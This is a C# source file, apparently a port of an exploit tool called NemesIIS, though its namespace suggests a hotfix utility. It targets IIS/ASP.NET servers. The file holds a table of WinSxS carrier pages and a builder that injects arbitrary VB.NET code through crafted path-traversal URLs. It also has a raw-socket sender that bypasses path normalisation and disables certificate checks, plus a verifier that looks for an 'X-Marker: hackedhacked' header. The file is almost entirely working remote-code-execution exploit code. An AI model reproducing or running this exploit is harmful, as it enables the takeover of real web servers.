using System;
using System.Collections.Generic;
using System.IO;
using System.Net;
using System.Net.Security;
using System.Net.Sockets;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Threading;

namespace IISHotFixer.Remote
{
    /// <summary>一条 WinSxS 载体路径。</summary>
    public sealed class CarrierEntry
    {
        public string Path;
        public string Label;
        public string Arch;
        public override string ToString() { return Label + " [" + Arch + "]"; }
    }

    /// <summary>
    /// 从原 NemesIIS 工具（PyInstaller 包内 nemesiis_CVE-2026-142748.py）还原的载体表。
    /// 37 条：amd64/x86 的 netfx4- 页面 + 7 条 netfx-（.NET 2.0/3.5，排最后；其中 10.0.26100.1 两条在 Win11 26H2 实测命中）。
    /// </summary>
    public static class Carriers
    {
        private const string P64 = "Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_";
        private const string P86 = "Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_";
        private const string P64O = "Windows/WinSxS/amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_";
        private const string P86O = "Windows/WinSxS/x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_";
        private const string PAGE = "/default.aspx";

        public static readonly CarrierEntry[] All = new CarrierEntry[]
        {
            // ---- amd64 / netfx4 ----
            C(P64, "4.0.14305.0_none_b50de10ff887351c", "Server 2016", "amd64"),
            C(P64, "4.0.15713.0_none_a5d8238806c983c2", "Server 2019", "amd64"),
            C(P64, "4.0.15806.0_none_a7c19c2403ed1c0f", "Server 2022", "amd64"),
            C(P64, "4.0.15912.0_none_a9a412720117039d", "Server 2025", "amd64"),
            C(P64, "4.0.15920.100_none_9e7d724a3f25ca75", ".NET 4.8.1 amd64", "amd64"),
            C(P64, "4.0.15840.3_none_a7bb9f8a03f27cbe", "包 4.8.1 amd64", "amd64"),
            C(P64, "4.0.15744.161_none_9c8db9a4a9f36602", "包 4.8 amd64(待验证)", "amd64"),
            C(P64, "4.0.15552.17062_none_145a37d52c8d6cc5", "包 4.7.2 amd64(待验证)", "amd64"),
            C(P64, "4.0.9696.16561_none_daf8cb919299ee7a", "Win7 4.8 amd64", "amd64"),

            // ---- x86 / netfx4 ----
            C(P86, "4.0.14305.0_none_fcbb17e70d035e22", "Server 2016", "x86"),
            C(P86, "4.0.15713.0_none_ed855a5f1b45acc8", "Server 2019", "x86"),
            C(P86, "4.0.15806.0_none_ef6ed2fb18694515", "Server 2022", "x86"),
            C(P86, "4.0.15912.0_none_f151494915932ca3", "Server 2025", "x86"),
            C(P86, "4.0.15920.100_none_e62aa92153a1f37b", ".NET 4.8.1 x86(原文PoC)", "x86"),
            C(P86, "4.0.15840.3_none_ef68d661186ea5c4", "包 4.8.1 x86", "x86"),
            C(P86, "4.0.15744.161_none_e43af07bbe6f8f08", "包 4.8 x86", "x86"),
            C(P86, "4.0.15552.17062_none_5c076eac410995cb", "包 4.7.2 x86", "x86"),
            C(P86, "4.0.14928.17072_none_54c0ce049c17eb90", "包 4.7.1 x86", "x86"),
            C(P86, "4.0.14320.17035_none_b49003d23d027f4f", "包 4.7 x86", "x86"),
            C(P86, "4.0.10608.17020_none_6659cc18553657c6", "包 4.6.2 x86", "x86"),
            C(P86, "4.0.9696.16561_none_22a60268a7161780", "8.1/2012R2 4.8 x86", "x86"),
            C(P86, "4.0.9680.16462_none_2197a952a8096c9d", "8.1/2012R2 4.7.2 x86", "x86"),
            C(P86, "4.0.9664.16426_none_1d363a66af05244f", "8.1/2012R2 4.7.1 x86", "x86"),
            C(P86, "4.0.9648.17035_none_18da414ab5fbd672", "8.1/2012R2 4.7 x86", "x86"),
            C(P86, "4.0.9632.17020_none_17cb7076b6ef78c3", "8.1/2012R2 4.6.2 x86", "x86"),
            C(P86, "4.0.9296.16561_none_01eacd562be8b2fc", "8/2012 4.8 x86", "x86"),
            C(P86, "4.0.9280.16462_none_00dc74402cdc0819", "8/2012 4.7.2 x86", "x86"),
            C(P86, "4.0.9264.16426_none_fc7b055433d7bfcb", "8/2012 4.7.1 x86", "x86"),
            C(P86, "4.0.9248.17035_none_f81f0c383ace71ee", "8/2012 4.7 x86", "x86"),
            C(P86, "4.0.9232.17020_none_f7103b643bc2143f", "8/2012 4.6.2 x86", "x86"),

            // ---- netfx-（.NET 2.0/3.5，页面是 4349B 未压缩 C#，实测 404；仅作兜底） ----
            C(P86O, "10.0.19041.1_none_a0c3511bd585129a", "netfx2.0 Win10 x86", "x86"),
            C(P64O, "10.0.19041.1_none_59161a44c108e994", "netfx2.0 Win10 amd64", "amd64"),
            C(P86O, "10.0.14393.0_none_96dbb48be4b4810e", "netfx2.0 2016 x86", "x86"),
            C(P64O, "10.0.14393.0_none_4f2e7db4d0385808", "netfx2.0 2016 amd64", "amd64"),
            C(P86O, "6.3.9600.16384_none_fae7ec4908907629", "netfx2.0 2012R2 x86", "x86"),
            C(P64O, "10.0.26100.1_none_3c6d2502e391e75a", "netfx2.0 24H2/26H2 amd64", "amd64"),
            C(P86O, "10.0.26100.1_none_841a5bd9f80e1060", "netfx2.0 24H2/26H2 x86", "x86"),
        };

        private static CarrierEntry C(string prefix, string dir, string label, string arch)
        {
            return new CarrierEntry { Path = prefix + dir + PAGE, Label = label, Arch = arch };
        }

        /// <summary>排序：amd64 优先、现役系统优先、netfx- 排最后（原工具 ordered_paths 的等价实现）。</summary>
        public static List<CarrierEntry> Ordered(string preferArch)
        {
            var list = new List<CarrierEntry>(All);
            list.Sort(delegate (CarrierEntry a, CarrierEntry b)
            {
                return Score(a, preferArch).CompareTo(Score(b, preferArch));
            });
            return list;
        }

        private static int Score(CarrierEntry e, string preferArch)
        {
            int s = 0;
            if (e.Arch == "amd64") s -= 100;
            if (!string.IsNullOrEmpty(preferArch) && e.Arch != preferArch) s += 50;
            if (e.Path.IndexOf("_netfx-aspnet", StringComparison.OrdinalIgnoreCase) >= 0) s += 500;
            // 现役系统靠前
            string l = e.Label ?? "";
            if (l.StartsWith("Server 2025")) s += 0;
            else if (l.StartsWith("Server 2022")) s += 10;
            else if (l.StartsWith("Server 2019")) s += 20;
            else if (l.StartsWith("Server 2016")) s += 30;
            else s += 200;
            return s;
        }
    }

    /// <summary>VB.NET payload 与 URL 构造（照抄原工具 NemesIIS.build）。</summary>
    public static class NemesPayload
    {
        private const char U2028 = '\u2028';
        private const string LQ = "\u201c";
        private const string RQ = "\u201d";
        private const int Pad = 42;
        private const int Back = 14;
        private const int Trav = 8;
        public const int PathLimit = 640;

        private const string SafeChars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-._~!'()*:,=&;@$";

        /// <summary>检测用的 marker：写回 X-Marker 头，看到它就说明 VB 被执行了。</summary>
        public static readonly string[] MarkerLines = new string[]
        {
            "Dim r=HttpContext.Current.Response",
            "r.Headers(" + LQ + "X-Marker" + RQ + ")=" + LQ + "hackedhacked" + RQ,
            "r.End"
        };

        public static string Enc(string text)
        {
            var sb = new StringBuilder(text.Length * 2);
            foreach (char ch in text)
            {
                if (SafeChars.IndexOf(ch) >= 0) { sb.Append(ch); continue; }
                byte[] bytes = Encoding.UTF8.GetBytes(ch.ToString());
                foreach (byte b in bytes) sb.Append('%').Append(b.ToString("X2"));
            }
            return sb.ToString();
        }

        /// <summary>构造注入路径。carrier 必须是 Carriers.All 里的 Path。</summary>
        public static string Build(string carrier, string[] vbLines, string query, int counter)
        {
            var rnd = new Random(Guid.NewGuid().GetHashCode());
            string tail = string.Format("z{0:D5}{1:D5}", rnd.Next(0, 100000), counter);

            var lines = new List<string>();
            lines.Add(":" + RQ + ",1)");
            lines.Add("#If P=0");
            lines.Add("End Sub");
            lines.Add("Shared Sub New");
            if (vbLines != null) lines.AddRange(vbLines);
            lines.Add("End Sub");
            lines.Add("Sub R(__ctrl)");
            lines.Add("#Const P=1");
            lines.Add("#EndIf");
            lines.Add(U2028 + "'" + tail);

            string payload = string.Join(U2028.ToString(), lines);
            var sb = new StringBuilder(payload.Length * 2 + carrier.Length + 200);
            sb.Append("/(X(A))/").Append(Enc(payload));
            for (int i = 0; i < Trav; i++) sb.Append("/...");
            sb.Append('/').Append(carrier);
            sb.Append('/').Append(new string('s', Pad)).Append("/..?");
            for (int i = 0; i < Back; i++) sb.Append("\\..");
            sb.Append('?').Append(query);
            return sb.ToString();
        }
    }

    /// <summary>裸 socket 发 GET，绕开 HttpWebRequest 对 \.. 之类路径的规范化。</summary>
    internal sealed class RawHttp
    {
        public static TcpClient Connect(string host, int port, bool https, int timeoutMs)
        {
            var client = new TcpClient();
            IAsyncResult ar = client.BeginConnect(host, port, null, null);
            if (!ar.AsyncWaitHandle.WaitOne(timeoutMs))
            {
                try { client.Close(); } catch { }
                throw new IOException("连接超时");
            }
            client.EndConnect(ar);
            client.ReceiveTimeout = timeoutMs;
            client.SendTimeout = timeoutMs;
            return client;
        }

        public static Stream WrapTls(TcpClient client, string host, int timeoutMs)
        {
            ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12 | SecurityProtocolType.Tls11 | SecurityProtocolType.Tls;
            var ssl = new SslStream(client.GetStream(), false, delegate { return true; });
            ssl.AuthenticateAsClient(host);
            return ssl;
        }
    }

    /// <summary>marker 验证：只有「HTTP 200 + X-Marker: hackedhacked」才算命中。</summary>
    public static class NemesMarker
    {
        public sealed class Outcome
        {
            public bool Verified;
            public bool BudgetHit;
            public string Carrier;
            public string CarrierLabel;
            public int Tried;
            public int LastStatus;
            public string Error;
        }

        public static Outcome Verify(TargetSpec spec, int timeoutMs, int maxCarriers, string preferArch, int budgetMs)
        {
            var outcome = new Outcome { Tried = 0 };
            List<CarrierEntry> list = Carriers.Ordered(preferArch);
            int limit = maxCarriers > 0 ? Math.Min(maxCarriers, list.Count) : list.Count;
            int counter = 0;
            var clock = System.Diagnostics.Stopwatch.StartNew();
            for (int i = 0; i < limit; i++)
            {
                if (budgetMs > 0 && clock.ElapsedMilliseconds > budgetMs)
                {
                    outcome.BudgetHit = true;
                    break;
                }
                CarrierEntry c = list[i];
                counter++;
                outcome.Tried++;
                string path;
                try { path = NemesPayload.Build(c.Path, NemesPayload.MarkerLines, "x", counter); }
                catch (Exception ex) { outcome.Error = ex.Message; return outcome; }

                int status;
                Dictionary<string, string> headers;
                try { Raw(spec, path, timeoutMs, out status, out headers); }
                catch (Exception ex) { outcome.Error = ex.Message; continue; }
                outcome.LastStatus = status;
                if (status == 200)
                {
                    string v;
                    if (headers.TryGetValue("x-marker", out v) && v == "hackedhacked")
                    {
                        outcome.Verified = true;
                        outcome.Carrier = c.Path;
                        outcome.CarrierLabel = c.Label + " [" + c.Arch + "]";
                        return outcome;
                    }
                }
            }
            return outcome;
        }

        private static void Raw(TargetSpec spec, string path, int timeoutMs,
                                out int status, out Dictionary<string, string> headers)
        {
            status = 0;
            headers = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            using (TcpClient client = RawHttp.Connect(spec.Host, spec.Port, spec.Https, timeoutMs))
            {
                Stream stream = spec.Https ? RawHttp.WrapTls(client, spec.Host, timeoutMs) : (Stream)client.GetStream();
                using (stream)
                {
                    string req = "GET " + path + " HTTP/1.1\r\nHost: " + spec.Host
                                 + "\r\nConnection: close\r\n\r\n";
                    byte[] reqBytes = Encoding.GetEncoding("ISO-8859-1").GetBytes(req);
                    stream.Write(reqBytes, 0, reqBytes.Length);
                    stream.Flush();

                    var buf = new MemoryStream();
                    byte[] tmp = new byte[16384];
                    int total = 0;
                    while (total < 65536)
                    {
                        int n;
                        try { n = stream.Read(tmp, 0, tmp.Length); }
                        catch (IOException) { break; }
                        if (n <= 0) break;
                        buf.Write(tmp, 0, n);
                        total += n;
                        if (total >= 65536) break;
                    }
                    Parse(buf.ToArray(), out status, headers);
                }
            }
        }

        private static void Parse(byte[] data, out int status, Dictionary<string, string> headers)
        {
            status = 0;
            if (data == null || data.Length == 0) return;
            string text = Encoding.GetEncoding("ISO-8859-1").GetString(data);
            int headEnd = text.IndexOf("\r\n\r\n", StringComparison.Ordinal);
            string head = headEnd > 0 ? text.Substring(0, headEnd) : text;
            string[] lines = head.Split(new[] { "\r\n" }, StringSplitOptions.None);
            if (lines.Length == 0) return;
            string[] parts = lines[0].Split(' ');
            if (parts.Length >= 2)
            {
                int code;
                if (int.TryParse(parts[1], out code)) status = code;
            }
            for (int i = 1; i < lines.Length; i++)
            {
                int c = lines[i].IndexOf(':');
                if (c <= 0) continue;
                string k = lines[i].Substring(0, c).Trim();
                string v = lines[i].Substring(c + 1).Trim();
                if (!headers.ContainsKey(k)) headers[k] = v;
            }
        }
    }
}
